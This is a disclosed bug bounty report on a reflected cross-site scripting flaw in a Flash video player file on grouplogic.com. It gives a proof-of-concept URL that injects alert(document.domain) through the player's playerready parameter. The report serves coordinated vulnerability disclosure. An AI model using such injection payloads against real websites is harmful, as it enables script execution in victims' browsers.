---
title: "Flash Based Reflected XSS on www.grouplogic.com/jwplayer/player.swf"
type: raw-vuln-report
source: hackerone
program: acronis
platform_id: "859806"
url: https://hackerone.com/reports/859806
severity: low
state: closed
published: 2021-04-13
submitted: 2020-04-26
fetched_at: 2026-11-04
immutable: true
---

# Flash Based Reflected XSS on www.grouplogic.com/jwplayer/player.swf

## Report Details
- **Report ID**: 859806
- **URL**: https://hackerone.com/reports/859806
- **State**: Closed
- **Severity**: low
- **Submitted**: 2020-04-26T17:33:38.251Z
- **Disclosed**: 2021-04-13T13:24:03.004Z

## Reporter
- **Username**: ali
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: acronis

## Vulnerability Information
Hello there,
I hope you are well!

Steps:
1. Open firefox.
2. Go to http://www.grouplogic.com/jwplayer/player.swf?playerready=alert(document.domain) 
You will see xss alert.

## Impact

Reflected XSS

Regards,
@mygf

## Attachments
No attachments
